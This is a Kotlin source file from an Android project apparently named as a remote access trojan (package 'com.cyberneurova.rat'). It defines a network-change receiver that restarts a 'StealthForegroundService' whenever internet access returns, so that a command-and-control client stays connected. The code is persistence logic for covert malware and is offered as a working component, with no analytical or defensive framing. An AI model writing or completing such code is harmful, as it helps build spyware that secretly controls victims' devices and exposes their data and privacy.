package com.cyberneurova.rat.services

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import com.cyberneurova.rat.core.ConfigManager

class NetworkChangeReceiver : BroadcastReceiver() {

    override fun onReceive(context: Context, intent: Intent) {
        if (!ConnectivityManager.CONNECTIVITY_ACTION.equals(intent.action, ignoreCase = true)) {
            return
        }

        // Check if network is actually connected
        val connectivityManager = context.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val activeNetwork = connectivityManager.activeNetwork
        if (activeNetwork != null) {
            val capabilities = connectivityManager.getNetworkCapabilities(activeNetwork)
            if (capabilities != null && capabilities.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)) {
                // Network is available.
                // We don't directly connect here because C2Client is managed by Services.
                // However, we can trigger the Foreground Service to check its connection status.
                
                if (ConfigManager.isActive()) {
                    val serviceIntent = Intent(context, StealthForegroundService::class.java)
                    context.startService(serviceIntent)
                }
            }
        }
    }
}
